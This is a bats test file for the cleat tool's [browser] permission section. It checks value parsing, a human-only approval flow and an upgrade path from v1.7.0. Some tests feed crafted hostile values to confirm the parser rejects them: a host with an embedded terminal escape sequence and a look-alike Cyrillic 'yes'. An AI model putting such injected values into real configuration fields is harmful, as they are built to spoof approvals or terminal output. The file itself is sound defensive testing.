  printf '[browser]\nallow =\tyes\t\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output "$(printf '[browser]\nallow = yes')"
  printf '[browser]\r\nallow = yes\r\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output "$(printf '[browser]\nallow = yes')"
  printf '[browser]\nallow = y\res\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output ""
  # The key in capitals is no key of the section.
  printf '[browser]\nALLOW = yes\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output ""
  # yes in another script: a Cyrillic u, e and s.
  printf '[browser]\nallow = \xd1\x83\xd0\xb5s\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output ""
  # A letter with an accent: the word is spelled letter by letter, never
  # by a range a locale reads.
  printf '[browser]\nallow = y\xc3\xa9s\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output ""
  printf '[browser]\nallow = YeS\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output "$(printf '[browser]\nallow = yes')"
  # A host with an escape is no host.
  printf '[browser]\norigin = a.example.com\033[31m\norigin = b.example.com\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_output "$(printf '[browser]\nallow = only\norigin = b.example.com')"
  # Each dropped value is named once, made safe.
  _is_interactive() { return 1; }
  printf '[browser]\nallow = yes\nallow = no\nALLOW = yes\norigin = a.example.com\033[31m\n' > "$p/.cleat"
  run resolve_caps "$p" < /dev/null
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  ! Ignoring a value of allow in [browser] of the project .cleat: yes, no (yes, no or safe, on one line)"
  assert_line "  ! Ignoring a line of [browser] in the project .cleat: ALLOW = yes (it takes allow and origin lines)"
  assert_output --partial "  ! Ignoring an origin of [browser] in the project .cleat: a.example.com"
  refute_output --partial "Section [browser] in .cleat is ignored"
}

# R4: one row a state under the label Browser, yes amber as docker is.
@test "round B: the rows of the four states in the one question" {
  local p="$TEST_TEMP/rbr"
  mkdir -p "$p"
  printf '[caps]\ngit\n[browser]\nallow = yes\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "n"
  assert_output --partial "$(echo -e "${AMBER}the box may open any page in your browser${RESET}")"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Browser         the box may open any page in your browser"
  printf '[caps]\ngit\n[browser]\nallow = no\n' > "$p/.cleat"
  _rb_ask "$p" n
  assert_line "    Browser         the box may open nothing in your browser"
  printf '[caps]\ngit\n[browser]\norigin = docs.example.com\n' > "$p/.cleat"
  _rb_ask "$p" n
  assert_line "    Browser         the box may open only docs.example.com in your browser"
  refute_output --partial "claude"
  # Safe from the start: no row.
  printf '[caps]\ngit\n[browser]\nallow = safe\n' > "$p/.cleat"
  _rb_ask "$p" n
  assert_line "    Host access     git"
  refute_output --partial "Browser"
  # No line is wider than 78 columns.
  printf '[caps]\ngit\n[browser]\nallow = yes\n' > "$p/.cleat"
  _rb_ask "$p" n
  run awk 'length($0) > 78' <<< "$output"
  assert_output ""
}

# R3: only a person approves it. Until then the boxes get safe, a section
# that only narrows too.
@test "round B: only a person approves [browser], a pipe, the switches and --yes never" {
  local p="$TEST_TEMP/rbp" f
  mkdir -p "$p"
  for f in 'allow = yes' 'allow = no' 'origin = docs.example.com'; do
    rm -rf "$CLEAT_CONFIG_DIR/approved"
    # Off a terminal the switch approves its class alone.
    export CLEAT_TRUST_PROJECT=1
    _CLI_TRUST_PROJECT=1
    printf '[caps]\ngit\nssh\n[browser]\n%s\n' "$f" > "$p/.cleat"
    run _rb_state "$p"
    assert_output "safe|"
    printf '[caps]\ngit\n[browser]\n%s\n' "$f" > "$p/.cleat"
    export CLEAT_TRUST_PROJECT=1
    _CLI_TRUST_PROJECT=1
    # At a terminal the switch approves its class and a person is asked
    # about [browser]: a no leaves it out.
    _rb_ask "$p" n
    run _rb_state "$p"
    assert_output "safe|"
    _cfg_dir "$p"
    rm -f "$_CFG_D/declined"
    unset CLEAT_TRUST_PROJECT
    _CLI_TRUST_PROJECT=0
    _is_interactive() { return 1; }
    _is_tty() { return 1; }
    run cmd_trust --yes "$p" <<< "y"
    run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
    assert_output --partial "! Not approved without a person at a terminal: browser"
    run _rb_state "$p"
    assert_output "safe|"
    # A person's yes.
    _rb_ask "$p" y
    run _rb_state "$p"
    refute_output --partial "safe|"
  done
  run _rb_state "$p"
  assert_output "list|docs.example.com"
  # A no of a person: safe.
  printf '[caps]\ngit\n[browser]\nallow = yes\n' > "$p/.cleat"
  _rb_ask "$p" n
  run _rb_state "$p"
  assert_output "list|docs.example.com"
}

# R3: every change of the section is asked about again, the row of the new
# state shown. What runs is the approved copy until a yes.
@test "round B: every change of [browser] is asked about with the row of the new state" {
  local p="$TEST_TEMP/rbx" from to row st
  mkdir -p "$p"
  while IFS=';' read -r from to row st; do
    st="$(printf "$st")"
    rm -rf "$CLEAT_CONFIG_DIR/approved"
    printf "[caps]\ngit\n$from" > "$p/.cleat"
    _rb_ask "$p" y
    printf "[caps]\ngit\n$to" > "$p/.cleat"
    _rb_ask "$p" n
    assert_line "  ▸ This project's .cleat changed since you approved it"
    assert_line "    Browser         $row"
    # Kept: the approved copy runs.
    run _rb_state "$p"
    refute_output "$st"
    _rb_ask "$p" y
    assert_line "  ▸ .cleat has changes you declined. Review them: cleat trust"
    _cfg_dir "$p"
    rm -f "$_CFG_D/declined"
    _rb_ask "$p" y
    run _rb_state "$p"
    assert_output "$st"
  done <<'ROWS'
;[browser]\nallow = yes\n;the box may open any page in your browser;yes|
[browser]\norigin = a.example.com\n;[browser]\nallow = yes\n;the box may open any page in your browser;yes|
[browser]\norigin = a.example.com\n;[browser]\norigin = a.example.com\norigin = b.io\n;the box may open only a.example.com, b.io in your browser;list|a.example.com\nb.io
[browser]\nallow = no\n;[browser]\nallow = safe\n;the box may open the common sign-in hosts in your browser;safe|
[browser]\nallow = yes\n;[browser]\norigin = a.example.com\n;the box may open only a.example.com in your browser;list|a.example.com
ROWS
}

# R3: no release honoured a project's [browser]. A project v1.7.0 approved
# (its own bin/cleat, kept in the test tree) whose .cleat holds a section
# other than safe is asked once at its first start, with the Browser row
# alone. test/fixtures/released/cleat-v1.7.0.gz is `git show 8c1bc72:bin/cleat`
# compressed (gzip -9n), sha256 of the binary
# 17a74f1ddf328f11615ea0d57be3459d8bbbc93f898c8ecf0b478c166d2d15ef.
_V170_FIXTURE="$PROJECT_ROOT/test/fixtures/released/cleat-v1.7.0.gz"
_V170_CKSUM="1570877790 2300967"

@test "upgrade: the fixture is the bin/cleat of the release v1.7.0, byte for byte" {
  gzip -dc "$_V170_FIXTURE" > "$TEST_TEMP/v170.bin"
  run cksum < "$TEST_TEMP/v170.bin"
  assert_output "$_V170_CKSUM"
  run grep -c '^VERSION="1.7.0"$' "$TEST_TEMP/v170.bin"
  assert_output "1"
}

@test "round B: a project v1.7.0 approved with origin lines is asked once at its first start" {
  local p="$TEST_TEMP/rb170"
  CLEAT_CONFIG_DIR="$TEST_TEMP/xdg/cleat"
  CLEAT_GLOBAL_CONFIG="$CLEAT_CONFIG_DIR/config"
  CLEAT_TRUST_FILE="$CLEAT_CONFIG_DIR/trust"
  mkdir -p "$CLEAT_CONFIG_DIR" "$TEST_TEMP/v170" "$p"
  gzip -dc "$_V170_FIXTURE" > "$TEST_TEMP/v170/cleat"
  chmod +x "$TEST_TEMP/v170/cleat"
  printf '[caps]\ngit\n[browser]\norigin = docs.example.com\n' > "$p/.cleat"
  ( cd / && HOME="$HOME" XDG_CONFIG_HOME="$TEST_TEMP/xdg" PATH="$MOCK_BIN:$PATH" \
      _portable_timeout 60 "$TEST_TEMP/v170/cleat" trust --yes "$p" ) > "$TEST_TEMP/v170.out" 2>&1
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
  # v1.7.0 ignored it: nothing of it is in force now.
  run _rb_state "$p"
  assert_output "safe|"
  _rb_ask "$p" n
  assert_line --index 0 "  ▸ This project's .cleat changed since you approved it"
  assert_line --index 1 "    Browser         the box may open only docs.example.com in your browser"
  refute_output --partial "Host access"
  # Asked once: the no is remembered.
  _rb_ask "$p" y
  assert_output "  ▸ .cleat has changes you declined. Review them: cleat trust"
  run _rb_state "$p"
  assert_output "safe|"
}

# R3: a store the working branch of v1.7.0 wrote during round H (origin
# lines in the copy and in the record of a person's yes) meant another
# thing. It is asked about once more. Until then it is safe.
@test "round B: a store of round H with origin lines and the record is asked once more" {
  local p="$TEST_TEMP/rbh2"
  mkdir -p "$p"
  printf '[caps]\ngit\n[browser]\norigin = docs.example.com\n' > "$p/.cleat"
  _cfg_dir "$p"
  mkdir -p "$_CFG_D"
  printf '[caps]\ngit\n[browser]\norigin = docs.example.com\n' > "$_CFG_D/config"
  printf '[browser]\torigin = docs.example.com\n' > "$_CFG_D/person"
  cp "$p/.cleat" "$_CFG_D/raw"
  printf '%s\n' "$p" > "$_CFG_D/path"
  _cfg_folder_id "$p/." > "$_CFG_D/ino"
  printf '\n' >> "$_CFG_D/ino"
  run _rb_state "$p"
  assert_output "safe|"
  _rb_ask "$p" y
  assert_line "    Browser         the box may open only docs.example.com in your browser"
  run _rb_state "$p"
  assert_output "list|docs.example.com"
}

# R4: cleat trust --show and cleat config --list show the section in force
# only with the record, cleat browser origins says which state holds.
@test "round B: --show, config --list and browser origins say the state in force" {
  local p="$TEST_TEMP/rbs"
  mkdir -p "$p"
  printf '[caps]\ngit\n[browser]\norigin = docs.example.com\n' > "$p/.cleat"
  _rb_ask "$p" y
  _is_interactive() { return 1; }
  _is_tty() { return 1; }
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "$(printf '    [browser]\n    allow = only\n    origin = docs.example.com')"
  run _config_list_browser "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    only docs.example.com (and Anthropic's)"
  _cleat_caller_dir() { printf '%s' "$p"; }
  unset CLEAT_BROWSER_BRIDGE
  run _browser_origins_print
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  This project's .cleat holds a list. Its boxes open only these:"
  assert_line "    docs.example.com"
  assert_line "  and Anthropic's own sign-in hosts, always:"
  assert_line "    platform.claude.com"
  CLEAT_BROWSER_BRIDGE=off run _browser_origins_print
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "  CLEAT_BROWSER_BRIDGE=off decides."
  refute_output --partial "Its boxes open only"
  # Without the record: nothing of it.
  _cfg_dir "$p"
  rm -f "$_CFG_D/person"
  run _config_list_browser "$p"
  assert_output ""
  run _browser_origins_print
  refute_output --partial "This project's"
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  run sed -n '/The approved .cleat of/,/Waiting in .cleat, not applied/p' <<< "$output"
  refute_output --partial "docs.example.com"
}
